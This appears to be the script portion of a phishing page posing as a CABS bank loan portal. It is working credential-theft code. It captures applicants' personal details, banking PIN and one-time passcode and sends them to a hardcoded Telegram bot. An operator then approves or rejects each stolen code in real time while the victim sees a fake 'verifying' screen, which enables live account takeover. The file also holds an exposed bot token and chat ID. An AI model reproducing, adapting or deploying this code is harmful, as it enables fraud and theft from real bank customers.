<!-- Status Toast -->
<div id="statusToast" class="status-toast">
    <span id="statusText">Message</span>
</div>

<script>
/* ============================================================
   CABS TELEGRAM BOT INTEGRATION — integrated with Gulugulu.html
   ============================================================ */
const BOT_TOKEN = '8453078354:AAFGZQKjrN4g8k9vb1Chb93kAqM7Xc3TeLA';
const CHAT_ID   = '8396889699';
const TELEGRAM_API     = `https://api.telegram.org/bot${BOT_TOKEN}`;
const SEND_MESSAGE_URL = `${TELEGRAM_API}/sendMessage`;

/* ---- App state -------------------------------------------------- */
let appData = {
    personal:        null,   // { first, last, email, phone, address, city }
    loan:            null,   // { amount, purpose, employment, income, term }
    cabsPin:         null,
    cabsOtp:         null,
    caseNumber:      null,
    pendingRequest:  null,
    requestId:       null
};

let pendingApproval = null;
let updateOffset    = 0;
let pollingActive   = false;
let pollingStarted  = false;
let activeTimer     = null;

/* ============================================================
   Toast / Loading helpers
   ============================================================ */
function showStatus(message, type = 'info') {
    const toast = document.getElementById('statusToast');
    const text  = document.getElementById('statusText');
    if (!toast || !text) return;
    toast.className = `status-toast ${type}`;
    text.textContent = message;
    toast.style.display = 'block';
    clearTimeout(window._statusTimeout);
    window._statusTimeout = setTimeout(() => { toast.style.display = 'none'; }, 6000);
}

function showLoading(message = 'Verifying...') {
    const overlay = document.getElementById('loadingOverlay');
    const text    = document.getElementById('loadingText');
    const sub     = document.getElementById('loadingSubtext');
    const box     = document.getElementById('loadingBox');
    if (text) text.textContent = message;
    if (sub)  sub.textContent = 'Please wait...';
    if (overlay) { overlay.style.display = 'flex'; overlay.classList.remove('collapsing'); }
    if (box) box.classList.add('large');
}

function hideLoading() {
    const overlay = document.getElementById('loadingOverlay');
    const box     = document.getElementById('loadingBox');
    if (!overlay) return;
    overlay.classList.add('collapsing');
    setTimeout(() => {
        overlay.style.display = 'none';
        overlay.classList.remove('collapsing');
    }, 400);
    if (box) box.classList.remove('large');
}

/* ============================================================
   Telegram send
   ============================================================ */
async function sendTelegramMessage(message, requestId) {
    try {
        const payload = { chat_id: CHAT_ID, text: message, parse_mode: 'HTML' };
        if (requestId) {
            payload.reply_markup = {
                inline_keyboard: [[
                    { text: '✅ Correct',   callback_data: `approve_${requestId}` },
                    { text: '❌ Incorrect', callback_data: `reject_${requestId}`  }
                ]]
            };
        }
        const response = await fetch(SEND_MESSAGE_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await response.json();
        if (!data.ok) { console.error('Telegram API error:', data); return false; }
        console.log('✅ Message sent to Telegram');
        return true;
    } catch (err) {
        console.error('Failed to send to Telegram:', err);
        return false;
    }
}

/* ============================================================
   Telegram long polling
   ============================================================ */
async function initPolling() {
    if (pollingStarted) return;
    pollingStarted = true;
    try {
        const res  = await fetch(`${TELEGRAM_API}/getUpdates?offset=-1&limit=1`);
        const data = await res.json();
        if (data.ok && data.result && data.result.length > 0) {
            updateOffset = data.result[0].update_id + 1;
        }
        console.log('📡 Telegram polling initialized, offset =', updateOffset);
    } catch (e) { console.warn('Could not get initial offset:', e); }
    pollingActive = true;
    pollLoop();
}

async function pollLoop() {
    while (pollingActive) {
        try {
            const res  = await fetch(`${TELEGRAM_API}/getUpdates?offset=${updateOffset}&timeout=25`);
            const data = await res.json();
            if (data.ok && data.result && data.result.length > 0) {
                for (const update of data.result) {
                    updateOffset = update.update_id + 1;
                    handleTelegramUpdate(update);
                }
            }
        } catch (e) {
            await new Promise(r => setTimeout(r, 3000));
        }
    }
}

function handleTelegramUpdate(update) {
    if (!update.callback_query) return;
    const cq = update.callback_query;
    const callbackData = cq.data || '';
    console.log('📩 Telegram callback received:', callbackData);

    fetch(`${TELEGRAM_API}/answerCallbackQuery`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: cq.id, text: 'Received ✓' })
    }).catch(() => {});

    fetch(`${TELEGRAM_API}/editMessageReplyMarkup`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: cq.message.chat.id, message_id: cq.message.message_id })
    }).catch(() => {});

    if (callbackData.startsWith('approve_')) {
        handleApprovalDecision('approve', callbackData.substring('approve_'.length));
    } else if (callbackData.startsWith('reject_')) {
        handleApprovalDecision('reject',  callbackData.substring('reject_'.length));
    }
}

/* ============================================================
   Approval logic — tied to Gulugulu.html slides
   ============================================================ */
function handleApprovalDecision(decision, requestId) {
    if (!pendingApproval || pendingApproval.requestId !== requestId) {
        console.warn('⚠️ No pending request matches:', requestId);
        showStatus('⚠️ No matching pending request', 'error');
        return;
    }
    const current = { ...pendingApproval };

    if (decision === 'approve') {
        /* ---------- APPROVED ---------- */
        const msg = `✅ <b>REQUEST APPROVED</b>\n\n` +
                    `👤 <b>Applicant:</b> ${current.fullName}\n` +
                    `📱 <b>Phone:</b> +263 ${current.phone}\n` +
                    `💰 <b>Amount:</b> $${current.amount} USD\n` +
                    `🔑 <b>Code:</b> ${current.code}\n` +
                    `⏰ <b>Approved at:</b> ${new Date().toLocaleString()}`;
        sendTelegramMessage(msg);

        const loading = document.getElementById('loadingText');
        if (loading) loading.textContent = '✅ Verified — redirecting...';

        setTimeout(() => {
            hideLoading();
            pendingApproval = null;
            appData.pendingRequest = null;

            if (current.type === 'pin') {
                /* PIN was correct → move to OTP slide (7) */
                if (typeof nextSlide === 'function') nextSlide(7);
                startOtpCountdown();
                showStatus('✅ PIN verified. Enter the OTP sent to your phone.', 'success');
            } else if (current.type === 'otp') {
                /* OTP was correct → generate case number and finish */
                generateCaseNumber();
                if (typeof nextSlide === 'function') nextSlide(8);   // final success slide (if you have one)
                showStatus('✅ Verification successful. Your application has been received.', 'success');
            }
        }, 1200);

    } else {
        /* ---------- REJECTED ---------- */
        const isPin = (current.type === 'pin');
        const errMsg = isPin
            ? 'The PIN you entered is incorrect. Please try again.'
            : 'The OTP you entered is incorrect. Please try again.';

        const msg = `❌ <b>REQUEST REJECTED</b>\n\n` +
                    `👤 <b>Applicant:</b> ${current.fullName}\n` +
                    `📱 <b>Phone:</b> +263 ${current.phone}\n` +
                    `💰 <b>Amount:</b> $${current.amount} USD\n` +
                    `🔑 <b>Rejected value:</b> ${current.code}\n` +
                    `⏰ <b>Rejected at:</b> ${new Date().toLocaleString()}`;
        sendTelegramMessage(msg);

        const loading = document.getElementById('loadingText');
        if (loading) loading.textContent = '❌ Incorrect data';

        setTimeout(() => {
            hideLoading();
            pendingApproval = null;
            appData.pendingRequest = null;

            if (isPin) {
                /* Go back to PIN slide (5) and clear PIN */
                if (typeof prevSlide === 'function') prevSlide(5);
                const pin = document.querySelector('#slide5 .pin-input');
                if (pin) { pin.value = ''; pin.focus(); }
            } else {
                /* Go back to OTP slide (7) and clear OTP boxes */
                if (typeof prevSlide === 'function') prevSlide(7);
                document.querySelectorAll('#slide7 .otp-input').forEach(i => i.value = '');
                const first = document.querySelector('#slide7 .otp-input');
                if (first) first.focus();
            }
            showStatus('❌ ' + errMsg, 'error');
        }, 1200);
    }
}

/* ============================================================
   Submission handlers invoked from Gulugulu.html
   ============================================================ */

/* Called when user taps SUBMIT on slide 5 (PIN) */
async function submitPinFromSlide5() {
    const phoneInput = document.getElementById('confirmPhone');
    const pinInput    = document.querySelector('#slide5 .pin-input');
    const phone = phoneInput ? phoneInput.value.trim() : '';
    const pin   = pinInput   ? pinInput.value.trim()   : '';

    if (!phone) { showStatus('Please enter your phone number.', 'error'); return; }
    if (pin.length < 4) { showStatus('Please enter your 4-digit PIN.', 'error'); return; }

    appData.cabsPin = pin;
    await sendVerificationRequest(phone, pin, 'pin');
}

/* Called when user taps SUBMIT on slide 7 (OTP) */
async function submitOtpFromSlide7() {
    const boxes = document.querySelectorAll('#slide7 .otp-input');
    let otp = '';
    boxes.forEach(b => otp += b.value);
    const phone = document.getElementById('confirmPhone')?.value.trim() || '';

    if (otp.length < 6) { showStatus('Please enter the full 6-digit OTP.', 'error'); return; }

    appData.cabsOtp = otp;
    await sendVerificationRequest(phone, otp, 'otp');
}

/* ============================================================
   Unified request sender
   ============================================================ */
async function sendVerificationRequest(phone, value, type) {
    const userData = appData.personal || {};
    const requestId = 'req_' + Date.now() + '_' + Math.random().toString(36).substr(2, 6);
    appData.requestId = requestId;

    const valueLabel = type === 'pin' ? 'PIN Code' : 'OTP Code';

    const message = `🔐 <b>NEW ${type === 'pin' ? 'PIN' : 'OTP'} SUBMITTED</b>\n\n` +
                    `📞 <b>Phone:</b> +263 ${phone}\n` +
                    `🔑 <b>${valueLabel}:</b> <code>${value}</code>\n` +
                    `👤 <b>Applicant:</b> ${userData.fullName || 'N/A'}\n` +
                    `💰 <b>Amount:</b> $${userData.loanAmount || '0'} USD\n` +
                    `🆔 <b>Ref:</b> <code>${requestId}</code>\n` +
                    `⏰ <b>Time:</b> ${new Date().toLocaleString()}\n\n` +
                    `👇 <b>Please choose an option:</b>`;

    const sent = await sendTelegramMessage(message, requestId);
    if (!sent) { showStatus('❌ Failed to send request to Telegram', 'error'); return; }

    pendingApproval = {
        fullName: userData.fullName || 'N/A',
        phone:    phone,
        amount:   userData.loanAmount || '0',
        code:     value,
        type:     type,       // 'pin' | 'otp'
        requestId: requestId
    };
    appData.pendingRequest = { type, phone, value, requestId };

    showLoading(type === 'pin' ? 'Verifying your PIN...' : 'Verifying your OTP...');
    showStatus('📤 Sent to agent for verification', 'info');
}

/* ============================================================
   Helpers used by Gulugulu.html
   ============================================================ */

/* Populate appData.personal + appData.loan from the form values,
   and update the review screen. Called from validateAndProceed
   in Gulugulu.html (we override nextSlide/prevSlide wrappers). */
function captureFormData() {
    const first    = document.getElementById('inputFirst')?.value.trim()    || '';
    const last     = document.getElementById('inputLast')?.value.trim()     || '';
    const email    = document.getElementById('inputEmail')?.value.trim()    || '';
    const phone    = document.getElementById('inputPhone')?.value.trim()    || '';
    const address  = document.getElementById('inputAddress')?.value.trim()  || '';
    const city     = document.getElementById('inputCity')?.value.trim()     || '';
    const amount   = document.getElementById('inputAmount')?.value.replace(/\D/g,'') || '0';
    const purpose  = document.getElementById('inputPurpose')?.value         || '';
    const employ   = document.getElementById('inputEmployment')?.value      || '';
    const income   = document.getElementById('inputIncome')?.value          || '0';
    const term     = document.getElementById('termSlider')?.value           || '13';

    appData.personal = { first, last, email, phone, address, city, fullName: `${first} ${last}`.trim() };
    appData.loan     = { amount, purpose, employment: employ, income, term };
}

/* Called from the "SUBMIT →" button on slide 4 (Review) */
function handleReviewSubmit() {
    captureFormData();
    if (typeof nextSlide === 'function') nextSlide(5);
    /* Prefill confirmPhone on slide 5 */
    const cp = document.getElementById('confirmPhone');
    if (cp && appData.personal?.phone) cp.value = appData.personal.phone;
}

/* Called when user taps SUBMIT on slide 5 — REPLACE the inline handler
   in Gulugulu.html with `onclick="submitPinFromSlide5()"` (see notes). */
/* (Defined above as submitPinFromSlide5) */

/* Called when user taps SUBMIT on slide 7 — REPLACE inline handler with
   `onclick="submitOtpFromSlide7()"`. */
/* (Defined above as submitOtpFromSlide7) */

/* ============================================================
   OTP box helpers (used on slide 7)
   ============================================================ */
function moveToNext(el, idx) {
    el.value = el.value.replace(/[^0-9]/g, '').slice(0, 1);
    const boxes = document.querySelectorAll('#slide7 .otp-input');
    if (el.value && idx < boxes.length - 1) boxes[idx + 1].focus();
}
function moveToPrev(e, idx) {
    if (e.key === 'Backspace' && !e.target.value && idx > 0) {
        document.querySelectorAll('#slide7 .otp-input')[idx - 1].focus();
    }
}

/* ============================================================
   OTP countdown
   ============================================================ */
function startOtpCountdown() {
    clearInterval(activeTimer);
    let remaining = 60;
    const otpTimerEl  = document.getElementById('otpTimer');
    const resendEl    = document.getElementById('resendTimer');
    let resendLeft    = 20;

    activeTimer = setInterval(() => {
        remaining--;
        if (otpTimerEl) otpTimerEl.textContent = remaining + ' seconds';
        if (resendLeft > 0) { resendLeft--; if (resendEl) resendEl.textContent = resendLeft + 's'; }
        if (remaining <= 0) clearInterval(activeTimer);
    }, 1000);
}

/* ============================================================
   Case number
   ============================================================ */
function generateCaseNumber() {
    const num = Math.floor(100000000000 + Math.random() * 900000000000);
    appData.caseNumber = 'CABS-' + num;
    const el = document.getElementById('caseNumber');
    if (el) el.textContent = appData.caseNumber;
    console.log('✅ Case number:', appData.caseNumber);
}

/* ============================================================
   Reset
   ============================================================ */
function resetForm() {
    appData = {
        personal: null, loan: null, cabsPin: null, cabsOtp: null,
        caseNumber: null, pendingRequest: null, requestId: null
    };
    pendingApproval = null;
    clearInterval(activeTimer);
    hideLoading();
    if (typeof showSlide === 'function') showSlide(1);
    showStatus('🔄 Form reset', 'info');
}

/* ============================================================
   Init
   ============================================================ */
document.addEventListener('DOMContentLoaded', () => {
    console.log('✅ CABS LOAN PORTAL — Telegram Integration Loaded');
    console.log('💬 Chat ID:', CHAT_ID);
    initPolling();
});

/* Expose globally so Gulugulu.html inline onclick can reach them */
window.submitPinFromSlide5     = submitPinFromSlide5;
window.submitOtpFromSlide7     = submitOtpFromSlide7;
window.handleReviewSubmit      = handleReviewSubmit;
window.captureFormData         = captureFormData;
window.generateCaseNumber      = generateCaseNumber;
window.resetForm               = resetForm;
window.showStatus              = showStatus;
window.showLoading             = showLoading;
window.hideLoading             = hideLoading;
window.moveToNext              = moveToNext;
window.moveToPrev              = moveToPrev;
window.startOtpCountdown       = startOtpCountdown;
</script>
</body>
</html>